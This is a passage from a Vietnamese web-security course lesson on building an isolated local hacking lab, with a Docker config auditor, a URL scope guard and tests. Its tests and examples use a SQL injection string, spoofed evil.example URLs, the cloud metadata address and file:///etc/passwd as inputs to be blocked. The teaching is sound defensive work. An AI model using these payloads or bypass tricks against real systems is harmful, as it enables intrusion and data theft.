    safe: findings.length === 0,
    findings,
  };
}

function printReport(name, config) {
  const result = auditLabContainer(config);
  console.log('=== Audit: ' + name + ' ===');
  if (result.safe) {
    console.log('[PASS] All 6 lab isolation checks passed -&gt; SAFE TO RUN LOCALLY');
    return;
  }
  for (const f of result.findings) {
    console.log('[FAIL][' + f.level + '] ' + f.rule + ': ' + f.detail);
  }
  console.log('Verdict: UNSAFE (' + result.findings.length + ' issues found)');
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  const unsafeStudentConfig = {
    image: 'bkimminich/juice-shop',
    ports: ['3000:3000'],
    volumes: ['/var/run/docker.sock:/var/run/docker.sock'],
    privileged: true,
    capDrop: [],
    noNewPrivileges: false,
    memoryLimit: null,
    pidsLimit: null,
  };

  const safeJuiceShopConfig = {
    image: 'bkimminich/juice-shop',
    ports: ['127.0.0.1:3000:3000'],
    volumes: [],
    privileged: false,
    capDrop: ['ALL'],
    noNewPrivileges: true,
    memoryLimit: '512m',
    pidsLimit: 256,
  };

  printReport('UNSAFE student lab config', unsafeStudentConfig);
  console.log('');
  printReport('SAFE hardened Juice Shop config', safeJuiceShopConfig);
}</code></pre>
<div class="out">=== Audit: UNSAFE student lab config ===
[FAIL][CRITICAL] LOOPBACK_ONLY: Port "3000:3000" exposes the vulnerable app to LAN/Internet (use "127.0.0.1:3000:3000").
[FAIL][CRITICAL] NO_DANGEROUS_MOUNTS: Mount "/var/run/docker.sock:/var/run/docker.sock" lets a compromised lab touch the host OS or Docker daemon.
[FAIL][CRITICAL] NO_PRIVILEGED: privileged=true disables core Linux container isolation.
[FAIL][HIGH] DROP_CAPABILITIES: Add --cap-drop=ALL so the app cannot abuse extra Linux kernel capabilities.
[FAIL][HIGH] NO_NEW_PRIVILEGES: Add --security-opt=no-new-privileges to prevent privilege escalation.
[FAIL][MEDIUM] RESOURCE_LIMITS: Set both memoryLimit (e.g. "512m") and pidsLimit (e.g. 256).
Verdict: UNSAFE (6 issues found)

=== Audit: SAFE hardened Juice Shop config ===
[PASS] All 6 lab isolation checks passed -&gt; SAFE TO RUN LOCALLY</div>
<p><em>Vì sao ở Luật 1 ta tách chuỗi theo dấu <code>:</code> thay vì dùng <code>startsWith()</code>?</em> Khác với URL (nơi so tiền tố dễ bị qua mặt như Bẫy ở Bước 3 bên dưới), chuỗi <code>ports</code> của Docker không phải URL mà là định dạng <code>hostIP:hostPort:containerPort</code> ngăn cách bằng dấu <code>:</code>. Tách bằng <code>portSpec.split(':')</code> rồi kiểm tra đúng <code>parts.length === 3 &amp;&amp; parts[0] === '127.0.0.1'</code> giúp cô lập chính xác địa chỉ IP lắng nghe mà không gây nhầm lẫn với kiểu so tiền tố.</p>

<h4>Bước 3 — Xây bộ gác cổng phạm vi (Scope Guard) để script test không bao giờ bắn nhầm ra ngoài</h4>
<p>Mỗi khi bạn viết script Node.js để tự động gửi request kiểm thử bảo mật, hãy đặt một hàm <strong>Scope Guard (bộ gác cổng phạm vi)</strong> ngay trước lời gọi mạng để dù gõ nhầm biến môi trường, script cũng tuyệt đối không bao giờ bắn payload vào tên miền thật, máy trong mạng LAN hay địa chỉ metadata đám mây. Lưu <code>chay/sec-0-1-phong-thi-nghiem/03-luat-pham-vi-an-toan.mjs</code> và chạy:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 03-luat-pham-vi-an-toan.mjs — Khoá chặt phạm vi phòng lab cục bộ trước khi gửi bất kỳ request thử nào.</span>
import { pathToFileURL } from 'node:url';

const ALLOWED_LOOPBACK_HOSTS = new Set(['127.0.0.1', 'localhost', '[::1]']);
const ALLOWED_FIXED_PORTS = new Set([3000, 8080]);

function isAllowedLabPort(portNumber) {
  if (ALLOWED_FIXED_PORTS.has(portNumber)) return true;
  return portNumber &gt;= 18500 &amp;&amp; portNumber &lt;= 18599;
}

export function assertInLabScope(rawUrl) {
  let parsed;
  try {
    parsed = new URL(rawUrl);
  } catch {
    return { allowed: false, reason: 'Invalid URL syntax' };
  }

  if (parsed.protocol !== 'http:' &amp;&amp; parsed.protocol !== 'https:') {
    return { allowed: false, reason: 'Protocol not allowed: ' + parsed.protocol };
  }

  if (parsed.username || parsed.password) {
    return { allowed: false, reason: 'Credentials in URL authority are forbidden' };
  }

  const host = parsed.hostname.toLowerCase();
  if (!ALLOWED_LOOPBACK_HOSTS.has(host)) {
    return { allowed: false, reason: 'Non-loopback host blocked: ' + host };
  }

  const port = Number(parsed.port || (parsed.protocol === 'https:' ? 443 : 80));
  if (!isAllowedLabPort(port)) {
    return { allowed: false, reason: 'Port outside approved lab range: ' + port };
  }

  return { allowed: true, reason: 'Approved local lab target (' + host + ':' + port + ')' };
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  <span class="tok-comment">// Chứng minh vì sao kiểm bằng startsWith() dễ bị qua mặt bởi tên miền giả dạng</span>
  const spoofedUrl = 'http://127.0.0.1.evil.example:3000/api/search';
  console.log('Naive startsWith("http://127.0.0.1") on spoofed URL -&gt; ' + spoofedUrl.startsWith('http://127.0.0.1'));
  console.log('');

  const testTargets = [
    'http://127.0.0.1:3000/#/score-board',
    'http://localhost:18510/api/search?q=Apple',
    'http://127.0.0.1:8080/WebGoat',
    'http://127.0.0.1.evil.example:3000/api/search',
    'http://localhost@evil.example:3000/api/search',
    'http://0.0.0.0:3000/',
    'http://192.168.1.10:3000/',
    'http://169.254.169.254/latest/meta-data/',
  ];

  for (const target of testTargets) {
    const verdict = assertInLabScope(target);
    const tag = verdict.allowed ? '[ALLOW]' : '[BLOCK]';
    console.log(tag + ' ' + target + ' -&gt; ' + verdict.reason);
  }
}</code></pre>
<div class="out">Naive startsWith("http://127.0.0.1") on spoofed URL -&gt; true

[ALLOW] http://127.0.0.1:3000/#/score-board -&gt; Approved local lab target (127.0.0.1:3000)
[ALLOW] http://localhost:18510/api/search?q=Apple -&gt; Approved local lab target (localhost:18510)
[ALLOW] http://127.0.0.1:8080/WebGoat -&gt; Approved local lab target (127.0.0.1:8080)
[BLOCK] http://127.0.0.1.evil.example:3000/api/search -&gt; Non-loopback host blocked: 127.0.0.1.evil.example
[BLOCK] http://localhost@evil.example:3000/api/search -&gt; Credentials in URL authority are forbidden
[BLOCK] http://0.0.0.0:3000/ -&gt; Non-loopback host blocked: 0.0.0.0
[BLOCK] http://192.168.1.10:3000/ -&gt; Non-loopback host blocked: 192.168.1.10
[BLOCK] http://169.254.169.254/latest/meta-data/ -&gt; Non-loopback host blocked: 169.254.169.254</div>
<p><em>Vì sao lại chọn đúng các host và cổng này?</em> Trong <code>isAllowedLabPort</code>, cổng <code>3000</code> dành cho OWASP Juice Shop, cổng <code>8080</code> dành cho OWASP WebGoat, còn dải <code>18500–18599</code> là cổng của các demo trong khoá (chẳng hạn <code>18510</code> ở Demo 1 và <code>18520</code> ở ví dụ Spring Boot bên dưới). Trong <code>ALLOWED_LOOPBACK_HOSTS</code>, <code>[::1]</code> là loopback IPv6 (tương đương <code>127.0.0.1</code> bên IPv6); hàm <code>new URL('http://[::1]:3000/').hostname</code> giữ nguyên dấu ngoặc vuông và trả về <code>'[::1]'</code> chứ không phải <code>'::1'</code>, nên danh sách trắng lưu đúng chuỗi <code>'[::1]'</code> để khớp chính xác.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — kiểm tra danh sách trắng URL bằng <code>url.startsWith('http://127.0.0.1')</code> hay <code>url.includes('localhost')</code>.</strong> Nhìn ngay dòng 1 của kết quả trên: địa chỉ <code>http://127.0.0.1.evil.example:3000/api/search</code> bắt đầu bằng đúng chuỗi <code>http://127.0.0.1</code> nhưng thực chất trỏ ra tên miền <code>evil.example</code>! Tương tự, trong <code>http://localhost@evil.example:3000</code>, <code>localhost</code> bị hiểu là tên đăng nhập (username) còn máy chủ thật lại là <code>evil.example</code>. Lỗi so tiền tố chuỗi này cũng là nguyên nhân kinh điển làm vỡ lớp chống SSRF ngoài đời thật (xem Chương 6). Luôn phân tích URL bằng bộ phân tích chuẩn <code>new URL(rawUrl)</code> rồi đối chiếu chính xác <code>protocol</code>, cấm <code>username</code>/<code>password</code>, khớp chính xác <code>hostname</code> và <code>port</code>.</p></div>

<h4>Bước 4 — Khoá mọi quy tắc an toàn và bản vá bằng bộ test tự động</h4>
<p>Lưu <code>chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code> rồi chạy <code>node --test --test-reporter=spec chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 04-test-phong-lab.mjs — Bộ test tự động kiểm chứng cách ly lab, bộ gác cổng phạm vi và bản vá mini-lab.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { createMiniLab } from './01-mini-lab-co-lo.mjs';
import { auditLabContainer } from './02-kiem-cau-hinh-lab.mjs';
import { assertInLabScope } from './03-luat-pham-vi-an-toan.mjs';

test('patched mini-lab blocks SQL injection while keeping normal search working', async () =&gt; {
  const lab = createMiniLab({ hardened: true });
  try {
    const normalRes = await lab.handle(new Request('http://127.0.0.1:18510/api/search?q=Apple'));
    const normalBody = await normalRes.json();
    assert.equal(normalRes.status, 200);
    assert.equal(normalBody.count, 1);
    assert.equal(normalBody.items[0].name, 'Apple Juice');

    const sqliUrl = 'http://127.0.0.1:18510/api/search?q=' + encodeURIComponent("' OR 1=1--");
    const sqliRes = await lab.handle(new Request(sqliUrl));
    const sqliBody = await sqliRes.json();
    assert.equal(sqliRes.status, 200);
    assert.equal(sqliBody.count, 0);
  } finally {
    lab.close();
  }
});

test('patched mini-lab disables leftover /api/debug/config endpoint', async () =&gt; {
  const lab = createMiniLab({ hardened: true });
  try {
    const res = await lab.handle(new Request('http://127.0.0.1:18510/api/debug/config'));
    assert.equal(res.status, 404);
  } finally {
    lab.close();
  }
});

test('lab container audit catches exposed port and docker.sock mount, passes safe config', () =&gt; {
  const unsafe = auditLabContainer({
    ports: ['3000:3000'],
    volumes: ['/var/run/docker.sock:/var/run/docker.sock'],
    privileged: false,
    capDrop: [],
    noNewPrivileges: false,
    memoryLimit: null,
    pidsLimit: null,
  });
  assert.equal(unsafe.safe, false);
  const rules = unsafe.findings.map((f) =&gt; f.rule);
  assert.ok(rules.includes('LOOPBACK_ONLY'));
  assert.ok(rules.includes('NO_DANGEROUS_MOUNTS'));

  const safe = auditLabContainer({
    ports: ['127.0.0.1:3000:3000'],
    volumes: [],
    privileged: false,
    capDrop: ['ALL'],
    noNewPrivileges: true,
    memoryLimit: '512m',
    pidsLimit: 256,
  });
  assert.equal(safe.safe, true);
  assert.equal(safe.findings.length, 0);
});

test('scope guard allows local lab targets and blocks spoofed, LAN, and cloud metadata hosts', () =&gt; {
  assert.equal(assertInLabScope('http://127.0.0.1:3000/#/score-board').allowed, true);
  assert.equal(assertInLabScope('http://localhost:18510/api/search').allowed, true);
  assert.equal(assertInLabScope('http://127.0.0.1.evil.example:3000/').allowed, false);
  assert.equal(assertInLabScope('http://localhost@evil.example:3000/').allowed, false);
  assert.equal(assertInLabScope('http://169.254.169.254/latest/meta-data/').allowed, false);
  assert.equal(assertInLabScope('http://192.168.1.10:3000/').allowed, false);
});</code></pre>
<div class="out">✔ patched mini-lab blocks SQL injection while keeping normal search working (13.772875ms)
✔ patched mini-lab disables leftover /api/debug/config endpoint (0.302292ms)
✔ lab container audit catches exposed port and docker.sock mount, passes safe config (0.154709ms)
✔ scope guard allows local lab targets and blocks spoofed, LAN, and cloud metadata hosts (0.118375ms)
ℹ tests 4
ℹ suites 0
ℹ pass 4
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 74.5865</div>

<h3>Bên Spring Boot / Java: OWASP WebGoat và khoá hồ sơ cấu hình lab an toàn</h3>
<p>Vì bạn cũng học thêm <a href="/courses/spring-boot">Spring Boot</a> cho kỳ OJT sắp tới, có hai điểm thực chiến ánh xạ trực tiếp từ những gì bạn vừa làm bên Node.js:</p>
<ol>
  <li><strong>Ứng dụng lab tương đương cho Java — OWASP WebGoat:</strong> lệnh tham khảo trên máy cá nhân là <code>docker run --rm -p 127.0.0.1:8080:8080 --cap-drop=ALL --security-opt=no-new-privileges --memory=1g --pids-limit=256 webgoat/webgoat</code> (vẫn giữ chặt tiền tố <code>127.0.0.1:</code>!) rồi mở <code>http://127.0.0.1:8080/WebGoat</code> để thực hành các lỗ hổng trên nền Java/Spring. <em>(Đây là lệnh minh hoạ, chưa kiểm trong bài; nếu JVM bị OOM — thiếu bộ nhớ — hoặc thiếu pids thì tăng <code>--memory</code> và <code>--pids-limit</code>. Lưu ý thêm: image <code>webgoat/webgoat</code> còn kèm dịch vụ WebWolf ở cổng <code>9090</code> — không publish cổng <code>9090</code>, hoặc nếu bài tập cần thì viết rõ <code>127.0.0.1:9090:9090</code>.)</em></li>
  <li><strong>Khoá không cho tuyến lab/debug lọt lên production trong Spring Boot:</strong> Spring Boot có cơ chế <strong>Spring Profiles (hồ sơ cấu hình theo môi trường</strong>, ví dụ <code>lab</code> so với <code>prod</code>). Chú thích (annotation) <code>@Profile("lab")</code> đặt trên một lớp controller có nghĩa là: <em>chỉ khởi tạo và đăng ký controller này khi ứng dụng đang chạy đúng hồ sơ <code>lab</code></em> — trên bản <code>prod</code>, tuyến đó thậm chí không tồn tại trong bộ nhớ. Quan trọng không kém, tuyệt đối không cấu hình <code>management.endpoints.web.exposure.include=*</code> trên production vì Spring Boot Actuator sẽ phơi ra các đường dẫn cực nhạy cảm như <code>/actuator/env</code> hay <code>/actuator/heapdump</code> (phiên bản Java của tuyến <code>/api/debug/config</code> bị lộ trong Demo 1!).</li>
</ol>
<p><em>(Đoạn mã Java/properties dưới đây chỉ để minh hoạ — không chạy trong thư mục demo Node của bài; cùng hành vi khoá loopback và tắt tuyến debug như Demo 1 ở trên.)</em></p>
<pre><code class="language-java"><span class="tok-comment">// application-lab.properties: chỉ lắng nghe trên loopback và chỉ mở mục health</span>
<span class="tok-comment">// server.address=127.0.0.1</span>
<span class="tok-comment">// server.port=18520</span>
<span class="tok-comment">// management.endpoints.web.exposure.include=health</span>

import org.springframework.context.annotation.Profile;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RestController;
import java.util.Map;

<span class="tok-comment">// @Profile("lab") đảm bảo controller này KHÔNG BAO GIỜ được đăng ký khi chạy hồ sơ "prod"</span>
@Profile("lab")
@RestController
public class LabDebugController {

  @GetMapping("/api/lab/status")
  public Map&lt;String, String&gt; status() {
    return Map.of("mode", "local-lab-only", "bind", "127.0.0.1");
  }
}</code></pre>

<h3>Ở công ty làm thế nào</h3>
<p>Các đội ngũ kỹ thuật chuyên nghiệp áp dụng đúng tư duy cách ly phòng thí nghiệm này ở quy mô lớn — bạn sẽ thấy ngay khi đi thực tập OJT:</p>
<ul>
  <li><strong>Môi trường thử nghiệm tạm thời cô lập (ephemeral environments):</strong> thay vì test trên production hay dùng chung một máy chủ staging lộn xộn, đường ống CI dựng riêng một bản chạy thử ngắn hạn cho từng Pull Request, nạp hoàn toàn <strong>dữ liệu giả lập (synthetic data)</strong> — cấm tuyệt đối chép dữ liệu thật của khách hàng về máy lập trình viên — rồi tự huỷ khi PR được gộp.</li>
  <li><strong>Cổng truy cập nội bộ:</strong> mọi môi trường staging và QA đều đứng sau VPN (Virtual Private Network — mạng riêng ảo) công ty hoặc đăng nhập SSO (Single Sign-On — đăng nhập một lần) theo mô hình Zero Trust (không mặc định tin mạng nội bộ; chủ đề chuyên sâu ở khoá khác, học sau, không bắt buộc: <a href="/courses/network-security">Network Security &amp; Zero Trust</a>) thay vì mở thẳng IP công cộng.</li>
  <li><strong>Hiểu rõ ranh giới giữa Container và Máy ảo (VM — Virtual Machine):</strong> một <strong>máy ảo (VM)</strong> chạy hẳn nhân hệ điều hành (OS kernel) riêng trên tầng ảo hoá phần cứng (hypervisor), còn <strong>Docker container dùng chung nhân hệ điều hành của máy thật</strong> thông qua Linux namespaces (không gian tên cách ly) và cgroups (nhóm giới hạn tài nguyên). Nhờ vậy container rất nhẹ và nhanh, nhưng đồng nghĩa lỗi nhân Linux, cờ <code>--privileged</code> hay việc gắn <code>docker.sock</code> đều có thể dẫn tới <strong>thoát khỏi container (container escape)</strong> sang máy chủ thật. Khi phải phân tích mã độc chưa rõ nguồn gốc, đội an ninh dùng VM/microVM tách biệt chứ không chỉ dùng container thường (khoá khác, học sau, không bắt buộc: <a href="/courses/cloud-container-security">Cloud, Container &amp; Kubernetes Security</a>).</li>
  <li><strong>Lưu ý mạng bên trong container (<code>host.docker.internal</code> và SSRF):</strong> tiến trình bên trong container vẫn có thể gọi tới container anh em cùng mạng bridge, địa chỉ <code>host.docker.internal</code> trên Docker Desktop, hoặc địa chỉ metadata đám mây (<code>169.254.169.254</code>) nếu chạy trên máy ảo cloud — thêm một lý do nữa để không bao giờ đặt app cố ý có lỗ lên VPS và sẽ được học kỹ ở <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1 (SSRF)</a>.</li>
  <li><strong>Luật chơi kiểm thử chính thức (Rules of Engagement — RoE) và 3 chế độ kiểm thử:</strong> trước khi pentest (kiểm thử xâm nhập) nội bộ hay thuê bên ngoài, công ty luôn ký tài liệu phạm vi (scope) ghi rõ tên miền, dải IP, khung giờ cho phép, những hành động bị cấm (như tấn công làm quá tải DoS) và đầu mối liên hệ khẩn cấp. Đợt kiểm thử thường phân thành <strong>Black-box (hộp đen</strong> — không có mã nguồn hay tài liệu nội bộ), <strong>Grey-box (hộp xám</strong> — có tài khoản thử và tài liệu kiến trúc, phổ biến nhất cho web) và <strong>White-box (hộp trắng</strong> — có toàn bộ mã nguồn và cấu hình, chính là lợi thế của lập trình viên khi tự rà soát repo của mình!).</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Khác nhau giữa <code>docker run -p 3000:3000</code> và <code>docker run -p 127.0.0.1:3000:3000</code> là gì, và vì sao bật <code>ufw deny 3000</code> trên máy chủ Linux vẫn không chặn được lệnh thứ nhất?"</strong><br>
  <em>Trả lời ngắn gọn:</em> Không ghi địa chỉ IP phía trước, <code>-p 3000:3000</code> mặc định gắn <code>0.0.0.0:3000</code> (mở trên mọi giao diện mạng gồm LAN và IP công cộng). Trên Linux, Docker Engine chèn thẳng luật chuyển tiếp vào chuỗi <code>DOCKER</code> của <code>iptables</code>/<code>nftables</code> chạy trước luật của UFW, nên UFW không chặn được lưu lượng vào cổng Docker đã mở. Ghi rõ <code>-p 127.0.0.1:3000:3000</code> khoá cổng chỉ tiếp nhận kết nối từ chính máy đó qua giao diện loopback.</li>
  <li><strong>"Độ cách ly bảo mật của Docker container khác gì so với máy ảo (VM), và vì sao gắn <code>/var/run/docker.sock</code> vào container ứng dụng lại cực kỳ nguy hiểm?"</strong><br>
  <em>Trả lời ngắn gọn:</em> Máy ảo mô phỏng phần cứng và chạy nhân hệ điều hành riêng, còn container dùng chung nhân Linux của máy chủ thật và chỉ cách ly tiến trình bằng namespaces/cgroups. Khi gắn <code>/var/run/docker.sock</code> vào container, bất kỳ tiến trình nào bên trong đều gọi được thẳng API quản trị của Docker daemon: nếu ứng dụng bị lỗi chạy mã từ xa (RCE), kẻ tấn công có thể tạo ngay một container đặc quyền mới gắn thư mục gốc máy chủ để chiếm toàn quyền root trên máy thật.</li>
  <li><strong>"Bạn muốn tập tìm lỗ hổng web, hoặc vô tình phát hiện một lỗi bảo mật trên trang web của một công ty thật — bạn xử lý hai tình huống đó thế nào cho an toàn và đúng luật?"</strong><br>
  <em>Trả lời ngắn gọn:</em> Chỉ thực hành trên ứng dụng cố ý có lỗ do mình tự dựng cục bộ trên <code>127.0.0.1</code> (như OWASP Juice Shop hoặc WebGoat), nền tảng luyện tập chính thức (PortSwigger Academy), hoặc chương trình Bug Bounty / có văn bản uỷ quyền rõ phạm vi. Nếu vô tình thấy lỗi trên trang web thật, tôi dừng thử nghiệm ngay lập tức, không trích xuất dữ liệu hay thử thêm payload, và chỉ báo lại đúng những gì đã tình cờ thấy qua kênh liên hệ bảo mật chính thức của tổ chức đó.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li><strong>Chạy đủ 4 kịch bản lab cục bộ:</strong> chạy lần lượt <code>node chay/sec-0-1-phong-thi-nghiem/01-mini-lab-co-lo.mjs</code>, <code>02-kiem-cau-hinh-lab.mjs</code>, <code>03-luat-pham-vi-an-toan.mjs</code>, và <code>node --test --test-reporter=spec chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code>. Xác nhận bạn thấy <code>LAB_FLAG{hidden_item_exposed}</code> lộ ở Chế độ 1, biến mất ở Chế độ 2, và bộ test đạt <code>4/4</code>.</li>
  <li><strong>Mở rộng Bộ kiểm tra an toàn Docker:</strong> mở <code>chay/sec-0-1-phong-thi-nghiem/02-kiem-cau-hinh-lab.mjs</code>, thêm luật thứ 7 vào hàm <code>auditLabContainer(config)</code> để phát cảnh báo mức <code>CRITICAL</code> có mã <code>NO_HOST_NETWORK</code> mỗi khi <code>config.networkMode === 'host'</code> (vì <code>--network=host</code> bỏ luôn lớp cách ly mạng của container).</li>
  <li><strong>Viết thêm ca test thứ 5:</strong> mở <code>chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code>, thêm một khối <code>test(...)</code> truyền <code>networkMode: 'host'</code> vào <code>auditLabContainer</code> và khẳng định <code>result.safe === false</code> cùng <code>rules.includes('NO_HOST_NETWORK')</code>.</li>
  <li><strong>Kiểm tra ca biên của Bộ gác cổng phạm vi:</strong> gọi <code>assertInLabScope</code> với thêm ít nhất hai địa chỉ mới (ví dụ <code>http://[::1]:3000/</code> so với <code>file:///etc/passwd</code>) trong script hoặc tệp test để tự xác nhận vì sao từng địa chỉ được cho qua hay bị chặn.</li>
  <li><strong>(Tuỳ chọn, nếu máy đã cài Docker Desktop):</strong> khởi chạy OWASP Juice Shop bằng lệnh <code>docker run</code> đã tăng cứng với <code>-p 127.0.0.1:3000:3000</code>, kiểm tra <code>docker ps</code> in ra <code>127.0.0.1:3000-&gt;3000/tcp</code>, mở <code>http://127.0.0.1:3000/#/score-board</code> trên trình duyệt, rồi dừng gọn bằng <code>Ctrl+C</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> chạy <code>node --test --test-reporter=spec chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code> báo <code>tests 5</code>, <code>pass 5</code>, <code>fail 0</code>, và nếu bạn có chạy Juice Shop trong Docker thì sau khi dừng, <code>docker ps</code> không còn container cố ý có lỗ nào đang chạy sót lại.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Loopback (giao diện vòng lặp nội bộ <code>127.0.0.1</code>)</span><span class="v">Card mạng ảo chỉ tồn tại bên trong chính máy tính của bạn; máy khác trên Wi-Fi hay Internet không thể gọi vào.</span></div>
  <div class="kv"><span class="k">Wildcard bind (gắn mọi card mạng <code>0.0.0.0</code>)</span><span class="v">Lắng nghe kết nối trên tất cả giao diện mạng của máy; là mặc định của Docker khi bạn viết <code>-p 3000:3000</code> thiếu địa chỉ IP.</span></div>
  <div class="kv"><span class="k">OWASP Juice Shop (ứng dụng thử nghiệm của OWASP)</span><span class="v">Ứng dụng bán hàng cố ý có lỗ hổng viết bằng Node.js/Express/Angular có sẵn bảng điểm thử thách để học bảo mật hợp pháp tại chỗ.</span></div>
  <div class="kv"><span class="k">Linux Capabilities (đặc quyền hạt nhân Linux)</span><span class="v">Các quyền cấp hệ điều hành được chia nhỏ; tước bỏ bằng <code>--cap-drop=ALL</code> giúp thu hẹp thiệt hại nếu container bị chiếm.</span></div>
  <div class="kv"><span class="k">Container escape (thoát khỏi container)</span><span class="v">Tình huống kẻ tấn công vượt qua ranh giới container để chạm tới máy chủ thật — thường do bật <code>--privileged</code> hoặc gắn <code>/var/run/docker.sock</code>.</span></div>
  <div class="kv"><span class="k">Rules of Engagement / Scope (luật chơi &amp; phạm vi kiểm thử)</span><span class="v">Văn bản quy định rõ địa chỉ, cổng và kỹ thuật nào được phép thử nghiệm hợp pháp trong một đợt đánh giá bảo mật.</span></div>
  <div class="kv"><span class="k">Synthetic data (dữ liệu giả lập)</span><span class="v">Dữ liệu mồi sinh ra hoàn toàn giả dùng cho môi trường dev/lab để không bao giờ phơi dữ liệu thật của người dùng.</span></div>
  <div class="kv"><span class="k">White-box / Grey-box / Black-box (hộp trắng / hộp xám / hộp đen)</span><span class="v">Ba mức thông tin người kiểm thử có sẵn: đủ mã nguồn (hộp trắng), có tài khoản/tài liệu một phần (hộp xám), hoặc hoàn toàn không có thông tin nội bộ (hộp đen).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Phòng thí nghiệm bảo mật cục bộ là "tủ hút thí nghiệm" của lập trình viên: giúp bạn nhìn tận mắt lỗ hổng, tái hiện an toàn lỗi thật của dự án (như hai bài học MinIO và Socket.IO từ dự án sinh viên) và kiểm chứng bản vá mà không đụng tới người dùng thật.</li>
  <li>Luôn ánh xạ cổng Docker lab bằng <code>-p 127.0.0.1:3000:3000</code> — bỏ quên <code>127.0.0.1:</code> sẽ mở <code>0.0.0.0</code> ra cả Wi-Fi nội bộ và đi xuyên qua tường lửa UFW trên Linux.</li>
  <li>Tăng cứng mọi container cố ý có lỗ hổng bằng <code>--rm</code>, <code>--cap-drop=ALL</code>, <code>--security-opt=no-new-privileges</code>, <code>--memory</code>, <code>--pids-limit</code> và không gắn thư mục máy thật (tuyệt đối không gắn <code>docker.sock</code> hay <code>$HOME</code>).</li>
  <li>Không bao giờ dựng OWASP Juice Shop, WebGoat hay ứng dụng cố ý có lỗ lên VPS công cộng, và không nạp mật khẩu thật hay dữ liệu khách hàng thật vào phòng lab.</li>
  <li>Kiểm tra URL mục tiêu bằng <code>new URL()</code> đối chiếu đúng <code>protocol</code>, cấm <code>username</code>/<code>password</code>, khớp chính xác <code>hostname</code> loopback và dải <code>port</code> cho phép — tuyệt đối không dùng <code>startsWith()</code>.</li>
  <li>Chỉ kiểm thử trên <code>127.0.0.1</code>, nền tảng học hợp pháp hoặc mục tiêu có uỷ quyền bằng văn bản; bên Spring Boot luôn đặt tuyến lab sau <code>@Profile("lab")</code> và không mở <code>management.endpoints.web.exposure.include=*</code> trên production.</li>
</ul>

<a class="link-card" href="https://owasp.org/www-project-juice-shop/" target="_blank" rel="noopener">
  <span class="lc-ico">🧃</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop — Trang dự án chính thức</span><span class="lc-sub">Tổng quan, tài liệu chính thức và hướng dẫn dựng an toàn ứng dụng Node.js/Express cố ý có lỗ hổng của OWASP.</span></span>
</a>
<a class="link-card" href="https://github.com/juice-shop/juice-shop" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop — Kho mã nguồn GitHub chính thức</span><span class="lc-sub">Mã nguồn, tuỳ chọn chạy Docker và các bản phát hành để khởi chạy Juice Shop an toàn trên 127.0.0.1.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">OWASP Docker Security Cheat Sheet</span><span class="lc-sub">Chuẩn tăng cứng container: tước capabilities, no-new-privileges, giới hạn tài nguyên và lý do cấm gắn docker.sock.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy</span><span class="lc-sub">Hệ thống lab trực tuyến miễn phí và hợp pháp về SQLi, XSS, SSRF, phân quyền… chạy ngay trên trình duyệt.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 0.2 — Mô hình hoá mối đe doạ trong 20 phút</span><span class="lc-sub">Có phòng lab an toàn rồi, sang bài sau để học cách nhìn ra tài sản, bề mặt tấn công và mối đe doạ STRIDE trước khi viết code.</span></span>
</a>
<a class="link-card" href="/courses/docker">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">Đọc thêm (tuỳ chọn): Khoá Docker</span><span class="lc-sub">Ôn sâu hơn về ảnh Docker, container, ánh xạ cổng, volume và Docker Compose bất cứ khi nào bạn cần.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.2 — Threat modelling in 20 minutes|||0.2 — Mô hình hoá mối đe doạ trong 20 phút",
      slug: "sec-0-2-mo-hinh-de-doa",
      type: "LESSON",
      isFreePreview: true,
      description: "Cách lập mô hình hoá mối đe doạ thực dụng trong 20 phút trước khi viết code: xác định tài sản, kẻ tấn công, bề mặt tấn công, ranh giới tin cậy và quét STRIDE kèm demo chạy thật trên Node.js.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Lesson 0.2 · Security as a developer skill</span>
<h2>Spend 20 minutes walking the blueprint before you pour the concrete</h2>
